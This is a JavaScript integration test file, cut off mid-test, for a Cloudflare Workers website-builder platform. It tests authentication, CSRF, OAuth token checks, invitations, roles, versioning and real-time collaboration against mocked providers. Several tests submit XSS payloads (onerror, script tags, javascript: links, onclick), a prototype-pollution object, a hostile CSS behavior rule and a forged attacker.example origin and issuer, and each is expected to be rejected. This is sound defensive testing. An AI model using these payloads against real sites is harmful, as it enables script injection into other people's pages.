#!/usr/bin/env node
// Integration checks against real local workerd/D1. Provider HTTP is mocked;
// nothing connects to a Cloudflare account, Google account, or email recipient.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { mkdir, readFile } from 'node:fs/promises'
import { createHash, createHmac, randomBytes } from 'node:crypto'
import { build } from 'esbuild'
import { Miniflare, Response as LocalResponse } from 'miniflare'
import { exportJWK, generateKeyPair, SignJWT } from 'jose'

await mkdir('dist/platform', { recursive: true })
await build({ entryPoints: ['server/vibe/index.ts'], outfile: 'dist/platform/worker.mjs', bundle: true, format: 'esm', platform: 'browser', target: 'es2022', tsconfig: 'tsconfig.platform.json' })
const origin = 'https://vibe.example'
const secret = randomBytes(48).toString('base64url')
const sha = value => createHash('sha256').update(value).digest('base64url')
const mac = value => createHmac('sha256', secret).update(value).digest('base64url')
const timestamp = Math.floor(Date.now() / 1000)
const mail = []
let mailStatus = 201
const { privateKey, publicKey } = await generateKeyPair('RS256', { extractable: true })
const jwk = { ...await exportJWK(publicKey), kid: 'local-test-key', alg: 'RS256', use: 'sig' }
let googleToken = ''
let exchangedVerifier = ''
const outboundService = async request => {
  const url = new URL(request.url)
  if (url.origin === 'https://api.brevo.com' && url.pathname === '/v3/smtp/email' && request.method === 'POST') {
    mail.push(await request.json())
    return new LocalResponse('{}', { status: mailStatus, headers: { 'content-type': 'application/json' } })
  }
  if (url.origin === 'https://www.googleapis.com' && url.pathname === '/oauth2/v3/certs') return new LocalResponse(JSON.stringify({ keys: [jwk] }), { headers: { 'content-type': 'application/json' } })
  if (url.origin === 'https://oauth2.googleapis.com' && url.pathname === '/token' && request.method === 'POST') {
    exchangedVerifier = new URLSearchParams(await request.text()).get('code_verifier')
    return new LocalResponse(JSON.stringify({ id_token: googleToken }), { headers: { 'content-type': 'application/json' } })
  }
  // Mocked GitHub OAuth + REST / Git Data API
  if (url.origin === 'https://github.com' && url.pathname === '/login/oauth/access_token' && request.method === 'POST') {
    return new LocalResponse(JSON.stringify({ access_token: 'gho_mock_secret_token_1234567890', scope: 'read:user user:email repo read:org' }), { headers: { 'content-type': 'application/json' } })
  }
  if (url.origin === 'https://api.github.com') {
    if (url.pathname === '/user') return new LocalResponse(JSON.stringify({ id: 9001, login: 'alice-gh' }), { headers: { 'content-type': 'application/json' } })
    if (url.pathname === '/user/emails') return new LocalResponse(JSON.stringify([{ email: 'gh-new@example.com', primary: true, verified: true }]), { headers: { 'content-type': 'application/json' } })
    if (url.pathname === '/user/orgs') return new LocalResponse(JSON.stringify([{ login: 'GetLikha' }]), { headers: { 'content-type': 'application/json' } })
    if (url.pathname === '/user/repos' && request.method === 'GET') {
      return new LocalResponse(JSON.stringify([{ full_name: 'GetLikha/kape-site', name: 'kape-site', owner: { login: 'GetLikha' }, default_branch: 'main', private: false }]), { headers: { 'content-type': 'application/json' } })
    }
    if (url.pathname.includes('/git/ref/heads/')) return new LocalResponse(JSON.stringify({ object: { sha: '1111111111111111111111111111111111111111' } }), { headers: { 'content-type': 'application/json' } })
    if (url.pathname.includes('/git/commits/1111')) return new LocalResponse(JSON.stringify({ tree: { sha: '2222222222222222222222222222222222222222' } }), { headers: { 'content-type': 'application/json' } })
    if (url.pathname.endsWith('/git/blobs')) return new LocalResponse(JSON.stringify({ sha: '3333333333333333333333333333333333333333' }), { status: 201, headers: { 'content-type': 'application/json' } })
    if (url.pathname.endsWith('/git/trees')) return new LocalResponse(JSON.stringify({ sha: '4444444444444444444444444444444444444444' }), { status: 201, headers: { 'content-type': 'application/json' } })
    if (url.pathname.endsWith('/git/commits')) return new LocalResponse(JSON.stringify({ sha: 'abcdef1234567890abcdef1234567890abcdef12' }), { status: 201, headers: { 'content-type': 'application/json' } })
    if (url.pathname.includes('/git/refs/heads/') && request.method === 'PATCH') return new LocalResponse(JSON.stringify({ ok: true }), { headers: { 'content-type': 'application/json' } })
  }
  // Mocked Cloudflare Pages Direct Upload API
  if (url.origin === 'https://api.cloudflare.com') {
    if (url.pathname.endsWith('/pages/projects') && request.method === 'GET') {
      return new LocalResponse(JSON.stringify({ success: true, result: [] }), { headers: { 'content-type': 'application/json' } })
    }
    if (url.pathname.endsWith('/deployments') && request.method === 'POST') {
      return new LocalResponse(JSON.stringify({ success: true, result: { id: 'cf-dep-001', url: 'https://kape-demo.pages.dev' } }), { headers: { 'content-type': 'application/json' } })
    }
  }
  throw new Error('An unexpected external request was blocked by the integration harness.')
}
const mf = new Miniflare({ modules: true, scriptPath: 'dist/platform/worker.mjs', compatibilityDate: '2026-07-01', outboundService, d1Databases: ['DB'], durableObjects: { COLLAB_ROOM: 'CollabRoom' }, bindings: {
  APP_ORIGIN: origin, AUTH_SECRET: secret, GOOGLE_CLIENT_ID: 'local-test-client', GOOGLE_CLIENT_SECRET: randomBytes(32).toString('base64url'), GITHUB_CLIENT_ID: 'local-gh-client', GITHUB_CLIENT_SECRET: randomBytes(32).toString('base64url'), BREVO_API_KEY: randomBytes(32).toString('hex'), EMAIL_FROM: 'sender@example.com', REGISTRATION_MODE: 'invite', MAX_USERS: '20', MAX_SITES_PER_USER: '3', MAX_STORAGE_BYTES: String(64 * 1024 * 1024), ENABLE_COLLABORATION: 'true', ENABLE_ORGANIZATIONS: 'true', ENABLE_DIRECT_PUBLISHING: 'true',
} })
const db = await mf.getD1Database('DB')
for (const file of ['server/vibe/migrations/0001_platform.sql', 'server/vibe/migrations/0002_collaboration.sql', 'server/vibe/migrations/0003_orgs_and_publishing.sql']) {
  for (const statement of (await readFile(file, 'utf8')).split(';').map(statement => statement.trim()).filter(Boolean)) await db.prepare(statement).run()
}
const people = {}
for (const id of ['alice', 'bob', 'carol', 'dave', 'admin']) {
  const token = randomBytes(32).toString('base64url')
  people[id] = { token, csrf: mac(`csrf:${token}`), cookie: `__Host-vibe-session=${token}` }
  await db.prepare('INSERT INTO users(id,email,name,role,created_at) VALUES(?,?,?,?,?)').bind(id, `${id}@example.com`, id, id === 'admin' ? 'admin' : 'user', timestamp).run()
  await db.prepare('INSERT INTO sessions(token_hash,user_id,expires_at,created_at) VALUES(?,?,?,?)').bind(sha(token), id, timestamp + 3600, timestamp).run()
}
async function request(path, { user, method = 'GET', data, headers = {}, cookie } = {}) {
  const credentials = user ? people[user] : undefined
  const response = await mf.dispatchFetch(origin + path, { method, redirect: 'manual', headers: {
    ...(data !== undefined ? { 'Content-Type': 'application/json', Origin: origin } : {}),
    ...(credentials ? { Cookie: credentials.cookie, 'X-Vibe-Csrf': credentials.csrf } : {}),
    ...(cookie ? { Cookie: cookie } : {}), ...headers,
  }, ...(data === undefined ? {} : { body: typeof data === 'string' ? data : JSON.stringify(data) }) })
  const text = await response.text()
  let value
  try { value = JSON.parse(text) } catch { value = text }
  return { response, status: response.status, value }
}
const document = text => ({ pages: [{ id: 'home', component: `<main><h1>${text}</h1></main>` }] })
const save = (id, revision, text, user = 'alice') => request(`/api/projects/${id}`, { user, method: 'PUT', data: { name: 'A real site', expectedRevision: revision, data: document(text) } })
async function beginEmail(address, invite = '') {
  const response = await request('/api/auth/email/start', { method: 'POST', data: { email: address, invite } })
  assert.equal(response.status, 202, JSON.stringify(response.value))
  // waitUntil mail delivery can finish after the response; wait for this mock.
  for (let i = 0; i < 30 && !mail.some(item => item.to[0].email === address); i++) await new Promise(resolve => setTimeout(resolve, 10))
  const sent = mail.findLast(item => item.to[0].email === address)
  assert.ok(sent, 'The mocked provider must receive the actual email request before the code is verified.')
  return { challenge: response.value.challenge, code: sent?.textContent.match(/\b\d{8}\b/)[0], cookie: response.response.headers.get('set-cookie').split(';')[0] }
}
async function beginGoogle(extra = '', user) {
  const started = await request(`/api/auth/google/start${extra}`, { user })
  assert.equal(started.status, 302)
  const url = new URL(started.response.headers.get('location'))
  return { state: url.searchParams.get('state'), nonce: url.searchParams.get('nonce'), challenge: url.searchParams.get('code_challenge'), cookie: started.response.headers.get('set-cookie').split(';')[0] }
}
async function idToken(flow, address, subject, overrides = {}, options = {}) {
  return new SignJWT({ email: address, email_verified: true, nonce: flow.nonce, ...overrides }).setProtectedHeader({ alg: 'RS256', kid: 'local-test-key' }).setSubject(subject).setAudience(options.audience || 'local-test-client').setIssuer(options.issuer || 'https://accounts.google.com').setIssuedAt().setExpirationTime(options.expires || '5m').sign(options.key || privateKey)
}

try {
  await test('Cloudflare platform security and persistence integration', async t => {
    await t.test('does not expose secrets and requires a real session', async () => {
      const config = await request('/api/config')
      assert.equal(config.value.mode, 'cloud')
      assert.ok(!JSON.stringify(config.value).includes(secret))
      assert.equal((await request('/api/projects')).status, 401)
      const unauth = await request('/api/projects')
      assert.equal(unauth.value.errorCode, 'LW-AUTH-101')
      assert.match(unauth.value.refId, /^REF-[A-Z0-9]{6}$/)
      const own = await request('/api/session', { user: 'alice' })
      assert.equal(own.value.user.id, 'alice')
      assert.equal(own.value.csrf, people.alice.csrf)
      assert.equal(own.response.headers.get('cache-control'), 'no-store')
      assert.equal((await request('/api/projects', { user: 'alice', headers: { 'X-Vibe-Account': 'bob' } })).status, 401)
    })
    await t.test('rejects missing/cross-site origin and invalid CSRF before mutations', async () => {
      for (const headers of [{ Origin: 'https://attacker.example' }, { Origin: '' }, { 'X-Vibe-Csrf': 'wrong' }]) {
        assert.equal((await request('/api/projects/blocked', { user: 'alice', method: 'PUT', data: { name: 'Blocked', expectedRevision: 0, data: document('No') }, headers })).status, 403)
      }
      assert.equal((await request('/api/projects/blocked', { user: 'alice' })).status, 404)
    })
    await t.test('saves actual projects and excludes every other account’s data', async () => {
      assert.equal((await save('site', 0, 'Original')).status, 200)
      assert.equal((await request('/api/projects/site', { user: 'bob' })).status, 404)
      assert.equal((await request('/api/projects/site/history', { user: 'bob' })).status, 404)
      assert.equal((await save('site', 1, 'Stolen', 'bob')).status, 404)
      assert.equal((await request('/api/projects/site', { user: 'bob', method: 'DELETE', data: { expectedRevision: 1 } })).status, 404)
      assert.deepEqual((await request('/api/projects', { user: 'bob' })).value.projects, [])
      assert.equal((await request('/api/projects/site/versions/1', { user: 'bob' })).status, 404)
      assert.equal((await request('/api/projects', { user: 'alice' })).value.projects[0].data, undefined)
      assert.deepEqual((await request('/api/projects/site', { user: 'alice' })).value.project.data, document('Original'))
    })
    await t.test('accepts exactly one simultaneous writer and keeps immutable versions', async () => {
      const edits = await Promise.all([save('site', 1, 'Edit A'), save('site', 1, 'Edit B')])
      assert.deepEqual(edits.map(edit => edit.status).sort(), [200, 409])
      const history = (await request('/api/projects/site/history', { user: 'alice' })).value.versions
      assert.equal(history.length, 2)
      assert.equal(history[1].data, undefined)
      assert.deepEqual((await request('/api/projects/site/versions/1', { user: 'alice' })).value.project.data, document('Original'))
    })
    await t.test('preserves Unicode across D1 chunk boundaries', async () => {
      const prefix = JSON.stringify(document('')).indexOf('</h1>')
      const text = `${'a'.repeat(31999 - prefix)}😀${'b'.repeat(32000)}🪴`
      assert.equal((await save('unicode', 0, text)).status, 200)
      assert.deepEqual((await request('/api/projects/unicode', { user: 'alice' })).value.project.data, document(text))
    })
    await t.test('bounds project size/complexity and rejects prototype and script records', async () => {
      for (const data of [{ pages: [] }, { pages: [{ id: 'same' }, { id: 'same' }] }, { pages: [{ component: { type: 'script' } }] }, document('<img src=x onerror=alert(1)>'), document('<script>alert(1)</script>'), document('<a href="javascript&#58;alert(1)">Link</a>'), { pages: [{ component: { tagName: 'a', attributes: { href: 'javascript:alert(1)' } } }] }, JSON.parse('{"pages":[{}],"__proto__":{"polluted":true}}')]) {
        assert.equal((await request('/api/projects/invalid', { user: 'alice', method: 'PUT', data: { name: 'Invalid', expectedRevision: 0, data } })).status, 400)
      }
      assert.equal((await save('huge', 0, 'a'.repeat(530000))).status, 413)
      assert.equal((await request('/api/projects/invalid', { user: 'alice' })).status, 404)
    })
    await t.test('retains ten versions and restores by making a new accepted version', async () => {
      for (let revision = 2; revision < 13; revision++) assert.equal((await save('site', revision, `Version ${revision + 1}`)).status, 200)
      const versions = (await request('/api/projects/site/history', { user: 'alice' })).value.versions
      assert.equal(versions.length, 10)
      assert.equal(versions[0].revision, 13)
      const selected = (await request(`/api/projects/site/versions/${versions[9].revision}`, { user: 'alice' })).value.project
      const restored = await request('/api/projects/site', { user: 'alice', method: 'PUT', data: { name: selected.name, data: selected.data, expectedRevision: 13 } })
      assert.equal(restored.value.project.revision, 14)
      assert.deepEqual((await request('/api/projects/site', { user: 'alice' })).value.project.data, selected.data)
    })
    await t.test('caps sites without replacing existing projects and cascades explicit deletion', async () => {
      assert.equal((await save('third', 0, 'Third')).status, 200)
      assert.equal((await save('fourth', 0, 'Fourth')).status, 409)
      assert.equal((await request('/api/projects', { user: 'alice' })).value.projects.length, 3)
      assert.equal((await request('/api/projects/third', { user: 'alice', method: 'DELETE', data: { expectedRevision: 1 } })).status, 200)
      assert.equal((await db.prepare('SELECT COUNT(*) n FROM project_versions WHERE project_id=?').bind('third').first()).n, 0)
      assert.equal((await db.prepare('SELECT COUNT(*) n FROM project_chunks WHERE project_id=?').bind('third').first()).n, 0)
    })
    await t.test('protects admin endpoints and returns raw beta tokens only at creation', async () => {
      assert.equal((await request('/api/admin/invites', { user: 'alice' })).status, 403)
      const invite = await request('/api/admin/invites', { user: 'admin', method: 'POST', data: { email: 'new@example.com', maxUses: 1 } })
      assert.equal(invite.status, 201)
      assert.match(invite.value.code, /^[a-zA-Z0-9_-]{43}$/)
      assert.ok(!JSON.stringify((await request('/api/admin/invites', { user: 'admin' })).value).includes(invite.value.code))
      people.invite = invite.value
    })
    await t.test('sends an email code through the mocked provider and consumes it once in the bound browser', async () => {
      const login = await beginEmail('new@example.com', people.invite.code)
      assert.match(login.code, /^\d{8}$/)
      const data = { challenge: login.challenge, code: login.code }
      assert.equal((await request('/api/auth/email/verify', { method: 'POST', data, cookie: '__Host-vibe-email=wrong' })).status, 400)
      const accepted = await request('/api/auth/email/verify', { method: 'POST', data, cookie: login.cookie })
      assert.equal(accepted.status, 200, JSON.stringify(accepted.value))
      assert.match(accepted.response.headers.get('set-cookie'), /HttpOnly/)
      assert.match(accepted.response.headers.get('set-cookie'), /Secure/)
      assert.equal((await request('/api/auth/email/verify', { method: 'POST', data, cookie: login.cookie })).status, 400)
      const used = await db.prepare('SELECT uses FROM beta_invites WHERE id=?').bind(people.invite.id).first()
      assert.equal(used.uses, 1)
    })
    await t.test('does not send a code to an uninvited registration and throttles resends', async () => {
      const before = mail.length
      const denied = await request('/api/auth/email/start', { method: 'POST', data: { email: 'not-invited@example.com' } })
      assert.equal(denied.status, 202)
      assert.equal((await request('/api/auth/email/start', { method: 'POST', data: { email: 'not-invited@example.com' } })).status, 429)
      assert.equal(mail.length, before)
    })
    await t.test('limits passcode attempts and rejects an expired challenge', async () => {
      const login = await beginEmail('bob@example.com')
      const wrong = login.code === '00000000' ? '11111111' : '00000000'
      for (let i = 0; i < 5; i++) assert.equal((await request('/api/auth/email/verify', { method: 'POST', data: { challenge: login.challenge, code: wrong }, cookie: login.cookie })).status, 400)
      assert.equal((await request('/api/auth/email/verify', { method: 'POST', data: { challenge: login.challenge, code: login.code }, cookie: login.cookie })).status, 400)
      const expired = await beginEmail('alice@example.com')
      await db.prepare('UPDATE email_challenges SET expires_at=0 WHERE id=?').bind(expired.challenge).run()
      assert.equal((await request('/api/auth/email/verify', { method: 'POST', data: { challenge: expired.challenge, code: expired.code }, cookie: expired.cookie })).status, 400)
    })
    await t.test('rejects OAuth callbacks from another browser and does not bypass the invitation gate', async () => {
      const flow = await beginGoogle()
      googleToken = await idToken(flow, 'google-new@example.com', 'google-sub-new')
      const path = `/api/auth/google/callback?state=${flow.state}&code=local-code`
      const mismatch = await request(path, { cookie: '__Host-vibe-oauth=wrong' })
      assert.match(mismatch.response.headers.get('location'), /error=google/)
      const denied = await request(path, { cookie: flow.cookie })
      assert.match(denied.response.headers.get('location'), /error=google/)
      assert.equal(sha(exchangedVerifier), flow.challenge)
      assert.equal(await db.prepare('SELECT id FROM users WHERE email=?').bind('google-new@example.com').first(), null)
    })
    await t.test('verifies signed Google claims, requires explicit account linking, then recognizes the linked identity', async () => {
      const login = await beginGoogle()
      googleToken = await idToken(login, 'alice@example.com', 'google-sub-alice')
      const attempted = await request(`/api/auth/google/callback?state=${login.state}&code=local-code`, { cookie: login.cookie })
      assert.match(attempted.response.headers.get('location'), /error=link-email/)
      assert.equal(await db.prepare('SELECT subject FROM identities WHERE user_id=\'alice\'').first(), null)
      const link = await beginGoogle('?link=1', 'alice')
      googleToken = await idToken(link, 'alice@example.com', 'google-sub-alice')
      const linked = await request(`/api/auth/google/callback?state=${link.state}&code=local-code`, { cookie: `${link.cookie}; ${people.alice.cookie}` })
      assert.equal(linked.response.headers.get('location'), '/dashboard')
      assert.equal((await db.prepare('SELECT subject FROM identities WHERE user_id=\'alice\'').first()).subject, 'google-sub-alice')
      const reused = await request(`/api/auth/google/callback?state=${link.state}&code=local-code`, { cookie: `${link.cookie}; ${people.alice.cookie}` })
      assert.match(reused.response.headers.get('location'), /error=google/)
      const again = await beginGoogle()
      googleToken = await idToken(again, 'alice@example.com', 'google-sub-alice')
      const recognized = await request(`/api/auth/google/callback?state=${again.state}&code=local-code`, { cookie: again.cookie })
      assert.equal(recognized.response.headers.get('location'), '/dashboard')
      assert.match(recognized.response.headers.get('set-cookie'), /__Host-vibe-session=/)
    })
    await t.test('rejects a correctly signed token with the wrong nonce', async () => {
      const flow = await beginGoogle()
      googleToken = await idToken(flow, 'alice@example.com', 'google-sub-alice', { nonce: 'wrong' })
      const result = await request(`/api/auth/google/callback?state=${flow.state}&code=local-code`, { cookie: flow.cookie })
      assert.match(result.response.headers.get('location'), /error=google/)
      assert.ok(!result.response.headers.get('set-cookie').includes('__Host-vibe-session='))
    })
    await t.test('rejects wrong issuer, audience, expiry, unverified email and a foreign signing key', async () => {
      const foreign = await generateKeyPair('RS256')
      for (const options of [{ issuer: 'https://attacker.example' }, { audience: 'another-client' }, { expires: timestamp - 60 }, { key: foreign.privateKey }, { unverified: true }]) {
        const flow = await beginGoogle()
        googleToken = await idToken(flow, 'alice@example.com', 'google-sub-alice', options.unverified ? { email_verified: false } : {}, options)
        const result = await request(`/api/auth/google/callback?state=${flow.state}&code=local-code`, { cookie: flow.cookie })
        assert.match(result.response.headers.get('location'), /error=google/)
        assert.ok(!result.response.headers.get('set-cookie').includes('__Host-vibe-session='))
      }
    })
    await t.test('blocked users immediately lose API access and logout revokes the server session', async () => {
      assert.equal((await request('/api/admin/users/alice', { user: 'admin', method: 'PATCH', data: { status: 'blocked' } })).status, 200)
      assert.equal((await request('/api/projects', { user: 'alice' })).status, 401)
      await request('/api/admin/users/alice', { user: 'admin', method: 'PATCH', data: { status: 'approved' } })
      assert.equal((await request('/api/auth/logout', { user: 'bob', method: 'POST', data: {} })).status, 200)
      assert.equal((await request('/api/session', { user: 'bob' })).status, 401)
    })
    await t.test('failed provider delivery invalidates its code instead of leaving a usable challenge', async () => {
      mailStatus = 503
      const login = await beginEmail('admin@example.com')
      for (let i = 0; i < 30; i++) {
        const state = await db.prepare('SELECT consumed FROM email_challenges WHERE id=?').bind(login.challenge).first()
        if (state.consumed) break
        await new Promise(resolve => setTimeout(resolve, 10))
      }
      assert.equal((await request('/api/auth/email/verify', { method: 'POST', data: { challenge: login.challenge, code: login.code }, cookie: login.cookie })).status, 400)
      mailStatus = 201
    })
    await t.test('an invitation with one use cannot register two accounts concurrently', async () => {
      const created = await request('/api/admin/invites', { user: 'admin', method: 'POST', data: { maxUses: 1 } })
      const first = await beginEmail('race-one@example.com', created.value.code)
      const second = await beginEmail('race-two@example.com', created.value.code)
      const results = await Promise.all([first, second].map(login => request('/api/auth/email/verify', { method: 'POST', data: { challenge: login.challenge, code: login.code }, cookie: login.cookie })))
      assert.deepEqual(results.map(result => result.status).sort(), [200, 403])
      assert.equal((await db.prepare('SELECT uses FROM beta_invites WHERE id=?').bind(created.value.id).first()).uses, 1)
    })
    await t.test('revokes other sessions while retaining this device’s authenticated session', async () => {
      const result = await request('/api/auth/logout-others', { user: 'alice', method: 'POST', data: {} })
      assert.equal(result.status, 200)
      assert.ok(result.value.revoked >= 1)
      assert.equal((await request('/api/session', { user: 'alice' })).status, 200)
    })
    await t.test('requires fresh administrator authentication for access changes', async () => {
      await db.prepare('UPDATE sessions SET created_at=? WHERE token_hash=?').bind(timestamp - 1800, sha(people.admin.token)).run()
      assert.equal((await request('/api/admin/overview', { user: 'admin' })).status, 200)
      assert.equal((await request('/api/admin/invites', { user: 'admin', method: 'POST', data: {} })).status, 403)
      await db.prepare('UPDATE sessions SET created_at=? WHERE token_hash=?').bind(timestamp, sha(people.admin.token)).run()
    })
    await t.test('rejects unsafe vibeCssPlugins CSS and block markup on cloud project saves', async () => {
      const badCss = await request('/api/projects/bad-plugin-css', {
        user: 'alice',
        method: 'PUT',
        data: {
          name: 'Bad plugin',
          expectedRevision: 0,
          data: {
            pages: [{ id: 'home', name: 'Home', component: '<main>Hi</main>' }],
            vibeCssPlugins: [{ name: 'Evil', css: 'body { behavior: url(evil.htc); }' }],
          },
        },
      })
      assert.equal(badCss.status, 400)
      const badBlock = await request('/api/projects/bad-plugin-block', {
        user: 'alice',
        method: 'PUT',
        data: {
          name: 'Bad plugin block',
          expectedRevision: 0,
          data: {
            pages: [{ id: 'home', name: 'Home', component: '<main>Hi</main>' }],
            vibeCssPlugins: [{
              name: 'Bad block',
              css: '.ok { color: red; }',
              blocks: [{ id: 'b1', label: 'X', content: '<div onclick="alert(1)">x</div>' }],
            }],
          },
        },
      })
      assert.equal(badBlock.status, 400)
    })
    await t.test('enforces owner/editor/viewer roles, invitations, concurrent save conflicts, and bounded chat', async () => {
      // Create a fresh shared site owned by Alice
      assert.equal((await save('collab-site', 0, 'Initial Collab', 'alice')).status, 200)
      // Non-members cannot read site, chat, or members
      assert.equal((await request('/api/projects/collab-site', { user: 'dave' })).status, 404)
      assert.equal((await request('/api/projects/collab-site/chat', { user: 'dave' })).status, 404)

      // Alice invites Dave (email-locked editor) and Carol (viewer)
      const daveInv = await request('/api/projects/collab-site/invites', { user: 'alice', method: 'POST', data: { email: 'dave@example.com', role: 'editor', days: 7 } })
      assert.equal(daveInv.status, 201)
      const carolInv = await request('/api/projects/collab-site/invites', { user: 'alice', method: 'POST', data: { email: 'carol@example.com', role: 'viewer', days: 7 } })
      assert.equal(carolInv.status, 201)

      // Carol cannot claim Dave's email-locked invite
      assert.equal((await request('/api/collab/invites/accept', { user: 'carol', method: 'POST', data: { code: daveInv.value.code } })).status, 403)

      // Dave and Carol accept their invites
      assert.equal((await request('/api/collab/invites/accept', { user: 'dave', method: 'POST', data: { code: daveInv.value.code } })).status, 200)
      // Single-use invite cannot be reused
      assert.equal((await request('/api/collab/invites/accept', { user: 'dave', method: 'POST', data: { code: daveInv.value.code } })).status, 403)
      assert.equal((await request('/api/collab/invites/accept', { user: 'carol', method: 'POST', data: { code: carolInv.value.code } })).status, 200)

      // Dave sees shared site in project list with role 'editor' and can save revision 2
      const daveList = await request('/api/projects', { user: 'dave' })
      assert.equal(daveList.value.projects.find(p => p.id === 'collab-site')?.role, 'editor')
      assert.equal((await save('collab-site', 1, 'Edited by Dave', 'dave')).status, 200)
      // Dave cannot invite others or delete Alice's site
      assert.equal((await request('/api/projects/collab-site/invites', { user: 'dave', method: 'POST', data: { role: 'viewer' } })).status, 403)
      assert.equal((await request('/api/projects/collab-site', { user: 'dave', method: 'DELETE', data: { expectedRevision: 2 } })).status, 403)

      // Carol (viewer) can read site and post chat, but CANNOT save edits
      assert.equal((await request('/api/projects/collab-site', { user: 'carol' })).status, 200)
      assert.equal((await save('collab-site', 2, 'Viewer write attempt', 'carol')).status, 403)
      assert.equal((await request('/api/projects/collab-site/chat', { user: 'carol', method: 'POST', data: { body: 'Looks great!' } })).status, 201)
      const chatRes = await request('/api/projects/collab-site/chat', { user: 'alice' })
      assert.equal(chatRes.status, 200)
      assert.equal(chatRes.value.messages.at(-1)?.body, 'Looks great!')

      // Concurrent edit conflict between Alice and Dave on revision 2 -> exactly one wins, one gets 409
      const [aliceSave, daveSave] = await Promise.all([
        save('collab-site', 2, 'Alice concurrent edit', 'alice'),
        save('collab-site', 2, 'Dave concurrent edit', 'dave'),
      ])
      assert.deepEqual([aliceSave.status, daveSave.status].sort(), [200, 409])
    })
    await t.test('broadcasts real-time presence/chat over Durable Object WebSockets and kicks revoked collaborators', async () => {
      // Non-member WebSocket upgrade is rejected
      const nonMemberWs = await mf.dispatchFetch(`${origin}/api/projects/collab-site/realtime`, {
        headers: { Upgrade: 'websocket', Cookie: people.admin.cookie },
      })
      assert.equal(nonMemberWs.status, 404)

      const aliceRes = await mf.dispatchFetch(`${origin}/api/projects/collab-site/realtime`, {
        headers: { Upgrade: 'websocket', Cookie: people.alice.cookie },
      })
      assert.equal(aliceRes.status, 101)
      const aliceWs = aliceRes.webSocket
      aliceWs.accept()

      const daveRes = await mf.dispatchFetch(`${origin}/api/projects/collab-site/realtime`, {
        headers: { Upgrade: 'websocket', Cookie: people.dave.cookie },
      })
      assert.equal(daveRes.status, 101)
      const daveWs = daveRes.webSocket
      daveWs.accept()

      const aliceEvents = []
      aliceWs.addEventListener('message', ev => aliceEvents.push(JSON.parse(String(ev.data))))
      const daveEvents = []
      let daveCloseCode = 0
      daveWs.addEventListener('message', ev => daveEvents.push(JSON.parse(String(ev.data))))
      daveWs.addEventListener('close', ev => { daveCloseCode = ev.code })

      // Dave sends live cursor presence -> Alice receives it
      daveWs.send(JSON.stringify({ type: 'presence', pageId: 'home', selectedId: 'hero', cursor: { x: 0.42, y: 0.75 } }))
      await new Promise(resolve => setTimeout(resolve, 60))
      const presenceMsg = aliceEvents.findLast(e => e.type === 'presence')
      assert.ok(presenceMsg?.peers.some(p => p.userId === 'dave' && p.cursor?.x === 0.42))

      // Alice posts chat -> Dave receives real-time chat broadcast
      await request('/api/projects/collab-site/chat', { user: 'alice', method: 'POST', data: { body: 'Live ping!' } })
      await new Promise(resolve => setTimeout(resolve, 60))
      assert.ok(daveEvents.some(e => e.type === 'chat' && e.message?.body === 'Live ping!'))

      // Alice revokes Dave's membership -> Dave's WebSocket closes with 4003 and HTTP access is immediately gone
      assert.equal((await request('/api/projects/collab-site/members/dave', { user: 'alice', method: 'DELETE', headers: { Origin: origin } })).status, 200)
      await new Promise(resolve => setTimeout(resolve, 60))
      assert.equal(daveCloseCode, 4003)
      assert.equal((await request('/api/projects/collab-site', { user: 'dave' })).status, 404)

      aliceWs.close(1000, 'done')
      // Clean up collab-site so Alice's site count remains clean for subsequent tests
      const latest = await request('/api/projects/collab-site', { user: 'alice' })
      await request('/api/projects/collab-site', { user: 'alice', method: 'DELETE', data: { expectedRevision: latest.value.project.revision } })
    })
    await t.test('supports Penpot-style organizations with workspace isolation and granular permissions', async () => {
      const created = await request('/api/orgs', { user: 'alice', method: 'POST', data: { name: 'Kape Studio' } })
      assert.equal(created.status, 201)
      const orgId = created.value.organization.id

      // Non-members cannot view org projects or members
      assert.equal((await request(`/api/projects?org=${orgId}`, { user: 'dave' })).status, 404)
      assert.equal((await request(`/api/orgs/${orgId}/members`, { user: 'dave' })).status, 404)

      // Alice invites Dave as editor WITHOUT publish/delete rights, and Carol as viewer
      const mailBefore = mail.length
      const daveInv = await request(`/api/orgs/${orgId}/invites`, { user: 'alice', method: 'POST', data: { email: 'dave@example.com', role: 'editor', canPublish: false, canDeleteSites: false } })
      assert.equal(daveInv.status, 201)
      assert.equal(daveInv.value.emailed, true)
      assert.ok(daveInv.value.url.includes(`/dashboard?org_invite=${daveInv.value.code}`))
      assert.equal(mail.length, mailBefore + 1)
      assert.equal(mail.at(-1).to[0].email, 'dave@example.com')
      assert.ok(mail.at(-1).textContent.includes(daveInv.value.url))

      // Link-only invite (no email) returns emailed: false without calling Brevo
      const linkOnlyInv = await request(`/api/orgs/${orgId}/invites`, { user: 'alice', method: 'POST', data: { role: 'viewer' } })
      assert.equal(linkOnlyInv.status, 201)
      assert.equal(linkOnlyInv.value.emailed, false)
      assert.equal(mail.length, mailBefore + 1)

      // Provider failure falls back cleanly to copy-link (emailed: false, still 201 with valid URL)
      mailStatus = 500
      const carolInv = await request(`/api/orgs/${orgId}/invites`, { user: 'alice', method: 'POST', data: { email: 'carol@example.com', role: 'viewer' } })
      mailStatus = 201
      assert.equal(carolInv.status, 201)
      assert.equal(carolInv.value.emailed, false)
      assert.ok(carolInv.value.url.includes(`/dashboard?org_invite=${carolInv.value.code}`))

      assert.equal((await request('/api/orgs/invites/accept', { user: 'dave', method: 'POST', data: { code: daveInv.value.code } })).status, 200)
      assert.equal((await request('/api/orgs/invites/accept', { user: 'carol', method: 'POST', data: { code: carolInv.value.code } })).status, 200)

      // Alice creates an organization site — isolated from Personal workspace
      const orgSite = await request('/api/projects/org-kape', {
        user: 'alice',
        method: 'PUT',
        data: { name: 'Kape Org Site', expectedRevision: 0, orgId, data: document('Org Home') },
      })
      assert.equal(orgSite.status, 200)
      const personalList = await request('/api/projects', { user: 'alice' })
      assert.ok(!personalList.value.projects.some(p => p.id === 'org-kape'))
      const orgList = await request(`/api/projects?org=${orgId}`, { user: 'dave' })
      assert.ok(orgList.value.projects.some(p => p.id === 'org-kape'))

      // Dave can edit org site, but CANNOT configure publishing or delete without grants
      assert.equal((await save('org-kape', 1, 'Dave org edit', 'dave')).status, 200)
      assert.equal((await request('/api/projects/org-kape/publish-target', { user: 'dave', method: 'PUT', data: { provider: 'cloudflare', project: 'kape-demo' } })).status, 403)
      assert.equal((await request('/api/projects/org-kape', { user: 'dave', method: 'DELETE', data: { expectedRevision: 2 } })).status, 403)

      // Carol (viewer) cannot edit org site
      assert.equal((await save('org-kape', 2, 'Carol viewer edit', 'carol')).status, 403)

